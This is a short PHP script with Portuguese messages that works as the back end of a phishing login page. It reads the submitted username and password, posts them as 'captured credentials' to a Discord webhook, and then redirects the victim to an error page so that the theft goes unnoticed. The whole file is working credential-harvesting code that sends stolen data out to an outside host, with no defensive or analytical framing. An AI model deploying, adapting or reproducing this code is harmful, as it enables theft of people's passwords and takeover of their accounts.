<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $webhookUrl = "[DISCORDWEBHOOK]";

    $username = trim($_POST['username'] ?? '');
    $password = trim($_POST['password'] ?? '');

    if (!empty($username) && !empty($password)) {
        $mensagem = "**Credenciais capturadas:**\n\n" .
                    "**User:** `$username`\n\n" .
                    "**Pass:** `$password`\n\n" .
                    "8==========================================================D\n\n";

        $data = [
            "content" => $mensagem
        ];

        $options = [
            'http' => [
                'header'  => "Content-type: application/json\r\n",
                'method'  => 'POST',
                'content' => json_encode($data),
            ],
        ];

        $context = stream_context_create($options);
        @file_get_contents($webhookUrl, false, $context);
    }
}

header("Location: /erro.html");
exit();
?>
